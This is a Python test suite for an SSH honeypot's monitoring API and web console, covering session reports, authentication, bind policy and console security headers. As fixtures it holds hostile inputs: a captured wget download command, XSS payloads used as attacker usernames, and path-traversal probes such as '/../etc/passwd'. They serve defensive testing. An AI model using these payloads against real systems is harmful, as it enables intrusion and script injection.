"""API + console static-asset tests. Spins up the real server on an ephemeral port."""

import base64
import json
import re
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from api import server  # noqa: E402
from classifier import classifier as clf  # noqa: E402


def now_iso(delta_s=0):
    return (datetime.now(timezone.utc) + timedelta(seconds=delta_s)).isoformat()


def session_record(ip="203.0.113.5", username="root", password="x", commands=(), delta_s=-30, sid=None):
    start = now_iso(delta_s)
    return {
        "session_id": sid or f"{ip}-{username[:8]}-{delta_s}",
        "start_time": start, "end_time": start, "src_ip": ip, "src_port": 4000, "dst_port": 2222,
        "client_version": "SSH-2.0-test",
        "auth_attempts": [{"time": start, "username": username, "password": password, "accepted": True}],
        "commands": [{"time": start, "input": c} for c in commands],
        "disconnect_reason": "client_closed",
    }


def write_log(log_dir, records):
    day = datetime.now(timezone.utc).strftime("%Y-%m-%d")
    path = Path(log_dir) / f"ssh_honeypot_{day}.jsonl"
    with open(path, "a", encoding="utf-8") as f:
        for r in records:
            f.write(json.dumps(r) + "\n")


def write_heartbeat(log_dir, age_s=1, uptime_s=3700, port=2222):
    (Path(log_dir) / "heartbeat.json").write_text(json.dumps({
        "pid": 1, "host": "0.0.0.0", "port": port,
        "started_at": now_iso(-uptime_s), "updated_at": now_iso(-age_s),
    }))


class ServerFixture:
    def __init__(self, log_dir, user=None, password=None):
        self.httpd = server.build_server("127.0.0.1", 0, Path(log_dir), user=user, password=password)
        self.base = f"http://127.0.0.1:{self.httpd.server_address[1]}"
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def close(self):
        self.httpd.shutdown()
        self.httpd.server_close()

    def request(self, path, method="GET", headers=None):
        req = urllib.request.Request(self.base + path, method=method, headers=headers or {})
        try:
            with urllib.request.urlopen(req, timeout=5) as r:
                return r.status, dict(r.headers), r.read()
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers), e.read()

    def json(self, path, headers=None):
        status, hdrs, body = self.request(path, headers=headers)
        return status, json.loads(body)


class ApiTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        self.srv = ServerFixture(self.dir)

    def tearDown(self):
        self.srv.close()
        self.tmp.cleanup()

    def fresh(self):
        # Snapshot caches for a couple of seconds; rebuild the fixture to see new data.
        self.srv.close()
        self.srv = ServerFixture(self.dir)

    def test_empty_install_returns_zeros_not_placeholders(self):
        status, data = self.srv.json("/api/overview")
        self.assertEqual(status, 200)
        self.assertEqual(data["sessions"], [])
        s = data["summary"]
        self.assertEqual((s["sessions"], s["unique_ips"], s["credentials_captured"], s["threat_score"]), (0, 0, 0, 0))
        self.assertEqual(data["trap"]["state"], "offline")
        self.assertIsNone(data["trap"]["uptime_s"])

    def test_live_heartbeat_reports_armed_and_real_uptime(self):
        write_heartbeat(self.dir, age_s=1, uptime_s=3700, port=2222)
        _, data = self.srv.json("/api/overview")
        self.assertEqual(data["trap"]["state"], "armed")
        self.assertEqual(data["trap"]["port"], 2222)
        self.assertAlmostEqual(data["trap"]["uptime_s"], 3700, delta=5)

    def test_stale_heartbeat_reports_offline(self):
        write_heartbeat(self.dir, age_s=120)
        _, data = self.srv.json("/api/overview")
        self.assertEqual(data["trap"]["state"], "offline")
        self.assertIsNone(data["trap"]["uptime_s"])

    def test_corrupt_heartbeat_reports_offline(self):
        (self.dir / "heartbeat.json").write_text("{nope")
        _, data = self.srv.json("/api/overview")
        self.assertEqual(data["trap"]["state"], "offline")

    def test_sessions_are_newest_first_and_summary_matches_logs(self):
        write_log(self.dir, [
            session_record(ip="198.51.100.1", delta_s=-300, commands=["whoami"]),
            session_record(ip="198.51.100.2", delta_s=-200, commands=["wget http://203.0.113.9/x"]),
            session_record(ip="198.51.100.3", delta_s=-100),
        ])
        self.fresh()
        _, data = self.srv.json("/api/overview")
        self.assertEqual([s["src_ip"] for s in data["sessions"]], ["198.51.100.3", "198.51.100.2", "198.51.100.1"])
        self.assertEqual(data["summary"]["sessions"], 3)
        self.assertEqual(data["summary"]["credentials_captured"], 3)
        labels = {s["src_ip"]: s["label"] for s in data["sessions"]}
        self.assertEqual(labels["198.51.100.2"], clf.INTRUSION)
        self.assertEqual(labels["198.51.100.1"], clf.DISCOVERY)

    def test_attacker_markup_is_returned_verbatim_as_json_data(self):
        payload = "<img src=x onerror=alert(document.domain)>"
        write_log(self.dir, [session_record(username=payload, password="</script><script>alert(1)</script>",
                                            commands=["<svg onload=alert(1)>"])])
        self.fresh()
        status, hdrs, body = self.srv.request("/api/overview")
        self.assertTrue(hdrs["Content-Type"].startswith("application/json"))
        self.assertEqual(hdrs["X-Content-Type-Options"], "nosniff")
        data = json.loads(body)
        self.assertEqual(data["sessions"][0]["username"], payload)

    def test_sessions_endpoint_filters_and_validates(self):
        write_log(self.dir, [
            session_record(ip="198.51.100.1", delta_s=-50, commands=["whoami"]),
            session_record(ip="198.51.100.2", delta_s=-40, commands=["wget http://203.0.113.9/x"]),
        ])
        self.fresh()
        _, d = self.srv.json("/api/sessions?label=intrusion")
        self.assertEqual([s["src_ip"] for s in d["sessions"]], ["198.51.100.2"])
        _, d = self.srv.json("/api/sessions?ip=198.51.100.1")
        self.assertEqual(len(d["sessions"]), 1)
        _, d = self.srv.json("/api/sessions?limit=1")
        self.assertEqual(len(d["sessions"]), 1)
        for bad in ("limit=0", "limit=999", "limit=abc", "label=bogus", "ip=not-an-ip"):
            with self.subTest(bad=bad):
                self.assertEqual(self.srv.request("/api/sessions?" + bad)[0], 400)

    def test_methods_other_than_get_head_are_rejected(self):
        for m in ("POST", "PUT", "DELETE", "PATCH"):
            with self.subTest(m=m):
                self.assertEqual(self.srv.request("/api/overview", method=m)[0], 405)

    def test_head_has_no_body(self):
        status, hdrs, body = self.srv.request("/api/overview", method="HEAD")
        self.assertEqual((status, body), (200, b""))

    def test_unknown_paths_and_traversal_are_404(self):
        for p in ("/nope", "/../etc/passwd", "/%2e%2e/%2e%2e/etc/passwd", "/app.js/../../api/server.py",
                  "/api/server.py", "/webui/index.html", "/.git/config"):
            with self.subTest(path=p):
                self.assertEqual(self.srv.request(p)[0], 404)

    def test_console_assets_served_with_strict_headers(self):
        for p, ctype in (("/", "text/html"), ("/app.js", "text/javascript"), ("/style.css", "text/css")):
            status, hdrs, body = self.srv.request(p)
            self.assertEqual(status, 200)
            self.assertTrue(hdrs["Content-Type"].startswith(ctype))
            self.assertIn("script-src 'self'", hdrs["Content-Security-Policy"])
            self.assertNotIn("unsafe-inline", hdrs["Content-Security-Policy"])
            self.assertEqual(hdrs["X-Frame-Options"], "DENY")
        self.assertEqual(self.srv.request("/healthz")[0], 200)

    def test_malformed_log_lines_are_surfaced_not_fatal(self):
        write_log(self.dir, [session_record()])
        day = datetime.now(timezone.utc).strftime("%Y-%m-%d")
        with open(self.dir / f"ssh_honeypot_{day}.jsonl", "a") as f:
            f.write("{broken\n")
        self.fresh()
        _, data = self.srv.json("/api/overview")
        self.assertEqual(data["skipped_lines"], 1)
        self.assertEqual(len(data["sessions"]), 1)


class AuthTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.srv = ServerFixture(self.tmp.name, user="op", password="s3cret-pass")

    def tearDown(self):
        self.srv.close()
        self.tmp.cleanup()

    @staticmethod
    def basic(user, pw):
        return {"Authorization": "Basic " + base64.b64encode(f"{user}:{pw}".encode()).decode()}

    def test_unauthenticated_requests_are_refused_everywhere_but_healthz(self):
        for p in ("/", "/app.js", "/api/overview", "/api/sessions"):
            with self.subTest(path=p):
                status, hdrs, _ = self.srv.request(p)
                self.assertEqual(status, 401)
                self.assertIn("Basic", hdrs["WWW-Authenticate"])
        self.assertEqual(self.srv.request("/healthz")[0], 200)

    def test_wrong_credentials_are_refused(self):
        for h in (self.basic("op", "wrong"), self.basic("wrong", "s3cret-pass"), self.basic("", ""),
                  {"Authorization": "Basic !!!notbase64"}, {"Authorization": "Bearer s3cret-pass"}):
            with self.subTest(h=h):
                self.assertEqual(self.srv.request("/api/overview", headers=h)[0], 401)

    def test_correct_credentials_are_accepted(self):
        self.assertEqual(self.srv.request("/api/overview", headers=self.basic("op", "s3cret-pass"))[0], 200)
        self.assertEqual(self.srv.request("/", headers=self.basic("op", "s3cret-pass"))[0], 200)


class BindPolicyTests(unittest.TestCase):
    def test_refuses_public_bind_without_credentials(self):
        with tempfile.TemporaryDirectory() as d:
            with self.assertRaises(SystemExit):
                server.build_server("0.0.0.0", 0, Path(d))

    def test_allows_public_bind_with_credentials(self):
        with tempfile.TemporaryDirectory() as d:
            httpd = server.build_server("0.0.0.0", 0, Path(d), user="op", password="pw")
            httpd.server_close()

    def test_allows_loopback_without_credentials(self):
        with tempfile.TemporaryDirectory() as d:
            for host in ("127.0.0.1", "::1"):
                try:
                    httpd = server.build_server(host, 0, Path(d))
                except OSError:
                    continue  # no IPv6 in this environment
                httpd.server_close()


class ConsoleStaticTests(unittest.TestCase):
    """Guards that keep mock data and unsafe DOM sinks out of the console for good."""

    @classmethod
    def setUpClass(cls):
        cls.js = (ROOT / "webui" / "app.js").read_text()
        cls.html = (ROOT / "webui" / "index.html").read_text()
        cls.css = (ROOT / "webui" / "style.css").read_text()

    def test_no_html_injection_sinks_in_client_code(self):
        # Strip comments so the explanatory header doesn't trip the check.
        code = re.sub(r"/\*.*?\*/", "", self.js, flags=re.S)
        for sink in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function", "setAttribute('on"):
            self.assertNotIn(sink, code, f"unsafe sink {sink!r} in app.js")

    def test_no_inline_script_or_handlers(self):
        self.assertNotRegex(self.html, r"<script(?![^>]*\bsrc=)[^>]*>")
        self.assertNotRegex(self.html, r"\son[a-z]+\s*=")
        self.assertNotRegex(self.html, r"\sstyle\s*=")

    def test_no_third_party_requests(self):
        for name, text in (("index.html", self.html), ("app.js", self.js), ("style.css", self.css)):
            self.assertNotRegex(text, r"https?://", f"{name} references an external URL")

    def test_no_leftover_mock_values(self):
        blob = self.html + self.js
        for marker in ("45.142.198.21", "185.220.101.5", "193.32.162.9", "91.240.118.77", "prod-web-03",
                       "14d 06h", "sessions.length *", "* 37", "* 29", "* 41", "raspberry", "up from 41", "payload.sh"):
            self.assertNotIn(marker, blob, f"mock value {marker!r} still present")


if __name__ == "__main__":
    unittest.main()
